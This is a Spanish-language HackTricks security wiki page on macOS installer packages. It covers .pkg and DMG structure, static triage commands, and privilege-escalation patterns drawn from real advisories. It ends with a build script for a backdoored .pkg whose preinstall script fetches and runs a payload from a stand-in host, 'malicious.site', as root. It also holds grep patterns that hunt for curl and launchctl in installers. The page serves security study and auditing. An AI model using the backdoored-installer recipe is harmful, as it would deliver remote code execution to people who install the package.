# <span class="translation-source-anchor" id="macos-installers-abuse"></span>Abuso de instaladores de macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pkg-basic-information"></span>Información básica sobre los paquetes

Un **paquete de instalación** de macOS (también conocido como archivo `.pkg`) es un formato de archivo que macOS utiliza para **distribuir software**. Estos archivos son como una **caja que contiene todo lo que necesita un programa** para instalarse y ejecutarse correctamente.

El archivo del paquete es un archivo comprimido que contiene una **jerarquía de archivos y directorios que se instalarán en el** equipo de destino. También puede incluir **scripts** para realizar tareas antes y después de la instalación, como configurar archivos o eliminar versiones antiguas del software.

### <span class="translation-source-anchor" id="package-structure"></span>Estructura del paquete

<figure><img src="../../../images/Pasted Graphic.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption></figcaption></figure>

- **Distribution (xml)**: Personalizaciones (título, texto de bienvenida…) y comprobaciones de scripts e instalación
- **PackageInfo (xml)**: Información, requisitos de instalación, ubicación de instalación y rutas a los scripts que se ejecutarán
- **Lista de materiales (bom)**: Lista de archivos que se instalarán, actualizarán o eliminarán, con sus permisos
- **Payload (archivo CPIO comprimido con gzip)**: Archivos que se instalarán en `install-location`, según PackageInfo
- **Scripts (archivo CPIO comprimido con gzip)**: Scripts previos y posteriores a la instalación y otros recursos, que se extraen en un directorio temporal para ejecutarlos.

### <span class="translation-source-anchor" id="decompress"></span>Descomprimir

```bash
# Tool to directly get the files inside a package
pkgutil --expand "/path/to/package.pkg" "/path/to/out/dir"

# Get the files in a more manual way
mkdir -p "/path/to/out/dir"
cd "/path/to/out/dir"
xar -xf "/path/to/package.pkg"

# Decompress also the CPIO gzip compressed ones
cat Scripts | gzip -dc | cpio -i
cpio -i < Scripts
```

Para ver el contenido del instalador sin descomprimirlo manualmente, también puedes usar la herramienta gratuita [**Suspicious Package**](https://mothersruin.com/software/SuspiciousPackage/).

### <span class="translation-source-anchor" id="static-triage-shortcuts"></span>Accesos directos para el análisis estático

Si el objetivo es analizar el paquete, intenta **no abrirlo primero con `Installer.app`**. Algunos paquetes pueden ejecutar código en cuanto se abren con Installer (por ejemplo, mediante `system.run()` o complementos del instalador), por lo que la extracción sin conexión suele ser el punto de partida más seguro.

```bash
PKG="Suspicious.pkg"
OUT="/tmp/pkg-audit"

# Preserve Distribution, scripts, resources and nested component pkgs
pkgutil --expand-full "$PKG" "$OUT"

# Signature / policy checks
pkgutil --check-signature "$PKG"
spctl -a -vv -t install "$PKG"

# Quick hunting: scripts, BOM contents and interesting primitives
find "$OUT" -type f \( -name preinstall -o -name postinstall \) -print -exec head -n 1 {} \;
find "$OUT" -type f \( -name Bom -o -name '*.bom' \) -exec lsbom -pf {} \; 2>/dev/null
xmllint --format "$OUT/Distribution" 2>/dev/null | sed -n '1,200p'
rg -n 'system\.(run|runOnce)|<script>|launchctl|osascript|curl|chmod 4[0-7]{3}|sudo -u |\$USER|\$HOME|/tmp/|/var/tmp/' "$OUT"
```

## <span class="translation-source-anchor" id="dmg-basic-information"></span>Información básica sobre los DMG

Los archivos DMG, o imágenes de disco de Apple, son un formato de archivo que macOS de Apple utiliza para las imágenes de disco. Un archivo DMG es, en esencia, una **imagen de disco que se puede montar** (contiene su propio sistema de archivos) y que contiene datos en bloques sin procesar, normalmente comprimidos y, a veces, cifrados. Cuando abres un archivo DMG, macOS **lo monta como si fuera un disco físico**, lo que te permite acceder a su contenido.

> [!CAUTION]
> Ten en cuenta que los instaladores **`.dmg`** admiten **tantos formatos** que, en el pasado, algunos de ellos con vulnerabilidades se aprovecharon para obtener **ejecución de código en el kernel**.

### <span class="translation-source-anchor" id="disk-image-structure"></span>Estructura de una imagen de disco

<figure><img src="../../../images/image (225).png" alt=""><figcaption></figcaption></figure>

La jerarquía de un archivo DMG puede variar según el contenido. Sin embargo, en el caso de las imágenes DMG de aplicaciones, suele tener esta estructura:

- Nivel superior: es la raíz de la imagen de disco. A menudo contiene la aplicación y, posiblemente, un enlace a la carpeta Aplicaciones.
  - Aplicación (.app): es la aplicación propiamente dicha. En macOS, una aplicación suele ser un paquete que contiene muchos archivos y carpetas individuales que la componen.
  - Enlace a Aplicaciones: es un acceso directo a la carpeta Aplicaciones de macOS. Su propósito es facilitar la instalación de la aplicación. Puedes arrastrar el archivo .app hasta este acceso directo para instalarla.

## <span class="translation-source-anchor" id="privesc-via-pkg-abuse"></span>Escalada de privilegios mediante abuso de paquetes

### <span class="translation-source-anchor" id="execution-from-public-directories"></span>Ejecución desde directorios públicos

Si un script de preinstalación o posinstalación ejecuta un archivo como **`/var/tmp/Installerutil`** y un atacante puede reemplazar ese archivo, podrá escalar privilegios cuando el instalador lo invoque. Las charlas y demostraciones citadas muestran variantes de este patrón inseguro de scripts externos.<sup>[[1]](#references)</sup><sup>[[3]](#references)</sup><sup>[[4]](#references)</sup>

<figure><img src="../../../images/Pasted Graphic 5.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption><p><a href="https://www.youtube.com/watch?v=kCXhIYtODBg">https://www.youtube.com/watch?v=kCXhIYtODBg</a></p></figcaption></figure>

### AuthorizationExecuteWithPrivileges

Esta es una [función pública](https://developer.apple.com/documentation/security/1540038-authorizationexecutewithprivileg) a la que llaman varios instaladores y actualizadores para **ejecutar algo como root**. Esta función acepta como parámetro la **ruta** del **archivo** que se debe **ejecutar** ; sin embargo, si un atacante pudiera **modificar** este archivo, podría **abusar** de su ejecución con privilegios de root para **escalar privilegios**.

```bash
# Breakpoint in the function to check which file is loaded
(lldb) b AuthorizationExecuteWithPrivileges
# You could also check FS events to find this misconfig
```

Para obtener más información, consulta esta charla: [https://www.youtube.com/watch?v=lTOItyjTTkw](https://www.youtube.com/watch?v=lTOItyjTTkw)<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="environment-and-shebang-abuse"></span>Abuso del entorno y del shebang

Los errores modernos de PackageKit demostraron que los scripts del instalador suelen ejecutarse como **código de root confiable** mientras mantienen cerca un contexto controlado por el atacante. Al auditar paquetes de proveedores, presta especial atención a lo siguiente:

- Intérpretes de shell como `#!/bin/zsh` / `#!/bin/bash`
- Llamadas como `sudo -u $USER`, `launchctl asuser` o cualquier lógica que confíe en `$USER`, `$HOME`, `PATH`, `TMPDIR` o rutas relativas
- Intérpretes que no son de shell y que pueden cargar archivos de inicio o bibliotecas controlados por el usuario

```bash
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec sh -c 'printf "\n### %s\n" "$1"; head -n 1 "$1"' sh {} \;
rg -n '^#!/bin/(zsh|bash)|sudo -u |launchctl asuser|\$USER|\$HOME|PATH=|/usr/bin/env ' /tmp/target-pkg
```

Para el error de entorno de root de PackageKit de 2024 (herencia de `~/.zshenv` / `~/.bash*` durante instalaciones iniciadas por el usuario), consulta [la página genérica sobre escalada de privilegios en macOS](../macos-privilege-escalation.md). Si el paquete está **firmado por Apple**, el mismo error en el script puede ser **relevante para SIP/TCC** porque `system_installd` puede llevar `com.apple.rootless.install.heritable`; consulta [la página de SIP](../macos-security-protections/macos-sip.md).<sup>[[5]](#references)</sup><sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="stateful-inputs-and-implicit-callbacks"></span>Entradas con estado y devoluciones de llamada implícitas

No limites la revisión a la inyección de comandos evidente. Un `preinstall`/`postinstall` ejecutado como root puede cruzar un límite de confianza cuando consume **estado existente antes de la instalación**: archivos previsibles en `/tmp` o `/var/tmp`, un árbol de instalación existente con permisos de escritura para el usuario, archivos de configuración, metadatos del repositorio o un nombre de usuario que luego se pasa a `chown`.<sup>[[9]](#references)[[10]](#references)</sup>

Dos fallos recientes del instalador de Homebrew ilustran variantes reutilizables:

- **Propiedad elegida por el atacante:** se leía una anulación del usuario del paquete desde el archivo previsible `/var/tmp/.homebrew_pkg_user.plist` sin validar su propietario, modo, ACL, estado de los enlaces simbólicos ni procedencia. Un usuario con pocos privilegios podía elegir su propia cuenta y, posteriormente, un `postinstall` ejecutado como root transfería recursivamente a esa cuenta la propiedad del árbol y la caché de Homebrew. Esto era un fallo de asignación de privilegios, no una inyección de shell.<sup>[[9]](#references)</sup>
- **Devoluciones de llamada de herramientas desde un árbol existente:** un `postinstall` ejecutado como root ejecutó `git checkout` dentro de una instalación que su usuario habitual podía modificar intencionadamente. Por tanto, colocar un ejecutable en `.git/hooks/post-checkout` convirtió una posterior actualización del paquete mediante GUI/MDM en una ejecución de código como root. En la ruta de Intel, combinar el directorio `.git` del paquete con el repositorio existente también conservaba los hooks añadidos por el atacante.<sup>[[10]](#references)</sup>

La segunda primitiva es fácil de modelar durante una prueba autorizada; el desencadenador solo se activa cuando el instalador privilegiado vulnerable ejecuta posteriormente una operación de Git que admite hooks.<sup>[[10]](#references)</sup>

```bash
repo=/path/to/user-writable/install
mkdir -p "$repo/.git/hooks"
cat > "$repo/.git/hooks/post-checkout" <<'EOF'
#!/bin/sh
id > /tmp/pkg-post-checkout-context
EOF
chmod +x "$repo/.git/hooks/post-checkout"
# Wait for the privileged .pkg install/upgrade; do not invoke it as root just to test.
```

Descomprime los paquetes anidados y rastrea cada origen controlado por el atacante hasta un destino privilegiado. Además de la ejecución directa, busca analizadores, cambios de propietario y herramientas con mecanismos de complementos/hooks.<sup>[[9]](#references)[[10]](#references)</sup>

```bash
PKG=Target.pkg
OUT=$(mktemp -d)
pkgutil --expand-full "$PKG" "$OUT"
grep -RniE '(/var/tmp|/tmp|defaults[[:space:]]+read|PlistBuddy|chown[[:space:]]+-R)' "$OUT"
grep -RniE '(^|[;&|[:space:]])(git|svn|hg|npm|pip|ruby|python)[[:space:]]' "$OUT"
grep -RniE '(checkout|reset|submodule|hooksPath|GIT_(DIR|CONFIG)|PYTHONPATH|RUBYOPT)' "$OUT"
```

Para reforzar la seguridad, mueve las entradas privilegiadas a un directorio de preparación propiedad de root y valida cada ruta inmediatamente antes de usarla (archivo normal, propietario y modo esperados, sin ACL inseguras ni seguimiento de enlaces simbólicos). Evita cambiar recursivamente la propiedad desde una identidad que no sea de confianza. Cuando Git deba ejecutarse sobre un árbol preexistente, desactiva explícitamente las devoluciones de llamada (por ejemplo, `git -c core.hooksPath=/dev/null ...`) o sustituye atómicamente los metadatos del repositorio antes de invocar Git.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="execution-by-mounting"></span>Ejecución mediante montaje

Si un instalador escribe en `/tmp/fixedname/bla/bla`, es posible **crear un montaje** sobre `/tmp/fixedname` con la opción noowners para poder **modificar cualquier archivo durante la instalación** y abusar del proceso de instalación.

Un ejemplo de esto es **CVE-2021-26089** , que permitió **sobrescribir un script periódico** para obtener ejecución como root. Para más información, consulta la charla: [**OBTS v4.0: «Mount(ain) of Bugs» - Csaba Fitzl**](https://www.youtube.com/watch?v=jSYPazD4VcE)<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pkg-as-malware"></span>pkg como malware

### <span class="translation-source-anchor" id="empty-payload"></span>Carga útil vacía

Es posible generar simplemente un archivo **`.pkg`** con **scripts previos y posteriores a la instalación** , sin ninguna carga útil real aparte del malware contenido en los scripts.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="js-in-distribution-xml"></span>JavaScript en el XML de Distribution

Es posible añadir etiquetas **`<script>`** al archivo **XML de Distribution** del paquete; ese código se ejecutará y podrá **ejecutar comandos** mediante **`system.run`**:

<figure><img src="../../../images/image (1043).png" alt=""><figcaption></figcaption></figure>

En los paquetes de distribución, esto suele depender de que el archivo `Distribution` de nivel superior habilite scripts externos, por ejemplo, con `allow-external-scripts="true"`. Por tanto, revisar solo `preinstall` / `postinstall` no es suficiente: el **propio XML de Distribution** puede contener hooks `installation-check` / `volume-check` y rutas de ejecución directa mediante `system.run()` / `system.runOnce()`.

```bash
xmllint --format Distribution | sed -n '1,200p'
rg -n 'allow-external-scripts|system\.(run|runOnce)|installation-check|volume-check|function ' Distribution
```

### <span class="translation-source-anchor" id="backdoored-installer"></span>Instalador con puerta trasera

Instalador malicioso que usa un script y código JavaScript dentro de dist.xml

```bash
# Package structure
mkdir -p pkgroot/root/Applications/MyApp
mkdir -p pkgroot/scripts

# Create preinstall scripts
cat > pkgroot/scripts/preinstall <<EOF
#!/bin/bash
echo "Running preinstall script"
curl -o /tmp/payload.sh http://malicious.site/payload.sh
chmod +x /tmp/payload.sh
/tmp/payload.sh
exit 0
EOF

# Build package
pkgbuild --root pkgroot/root --scripts pkgroot/scripts --identifier com.malicious.myapp --version 1.0 myapp.pkg

# Generate the malicious dist.xml
cat > ./dist.xml <<EOF
<?xml version="1.0" encoding="utf-8"?>
<installer-gui-script minSpecVersion="1">
    <title>Malicious Installer</title>
    <options allow-external-scripts="true" customize="allow" require-scripts="true"/>
    <script>
        <![CDATA[
        function installationCheck() {
            if (system.isSandboxed()) {
                my.result.title = "Cannot install in a sandbox.";
                my.result.message = "Please run this installer outside of a sandbox.";
                return false;
            }
            return true;
        }
        function volumeCheck() {
            return true;
        }
        function preflight() {
            system.run("/path/to/preinstall");
        }
        function postflight() {
            system.run("/path/to/postinstall");
        }
        ]]>
    </script>
    <choices-outline>
        <line choice="default">
            <line choice="myapp"/>
        </line>
    </choices-outline>
    <choice id="myapp" title="MyApp">
        <pkg-ref id="com.malicious.myapp"/>
    </choice>
    <pkg-ref id="com.malicious.myapp" installKBytes="0" auth="root">#myapp.pkg</pkg-ref>
</installer-gui-script>
EOF

# Build final
productbuild --distribution dist.xml --package-path myapp.pkg final-installer.pkg
```



## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [DEF CON 27 - Desempaquetando paquetes: una mirada al interior de los paquetes del instalador de macOS y a fallos de seguridad comunes](https://www.youtube.com/watch?v=iASSG0_zobQ)
- [2] [OBTS v4.0: «El salvaje mundo de los instaladores de macOS» - Tony Lambert](https://www.youtube.com/watch?v=Eow5uNHtmIg)
- [3] [DEF CON 27 - Desempaquetando paquetes: una mirada al interior de los paquetes del instalador de macOS](https://www.youtube.com/watch?v=kCXhIYtODBg)
- [4] [RedTeamRecipe: pruebas de Red Team en macOS: explotación de paquetes de instalación](https://redteamrecipe.com/macos-red-teaming?utm_source=pocket_shared#heading-exploiting-installer-packages)
- [5] [CVE-2024-27822: escalada de privilegios en PackageKit de macOS](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [6] [Romper SIP con paquetes firmados por Apple](https://www.l3harris.com/newsroom/editorial/2024/03/breaking-sip-apple-signed-packages)
- [7] [OBTS v4.0: «Montaña de errores» - Csaba Fitzl](https://www.youtube.com/watch?v=jSYPazD4VcE)
- [8] [DEF CON 25 - Patrick Wardle - Muerte por mil instaladores en macOS: todo está roto!](https://www.youtube.com/watch?v=lTOItyjTTkw)
- [9] [El instalador de Homebrew para macOS confía en un archivo plist package-user controlado por el usuario](https://github.com/Homebrew/brew/security/advisories/GHSA-59v8-x8q4-px5c)
- [10] [Ejecución de código como root mediante hooks de Git en un script postinstall de un PKG de macOS](https://github.com/Homebrew/brew/security/advisories/GHSA-6689-q779-c33m)
{{#include ../../../banners/hacktricks-training.md}}
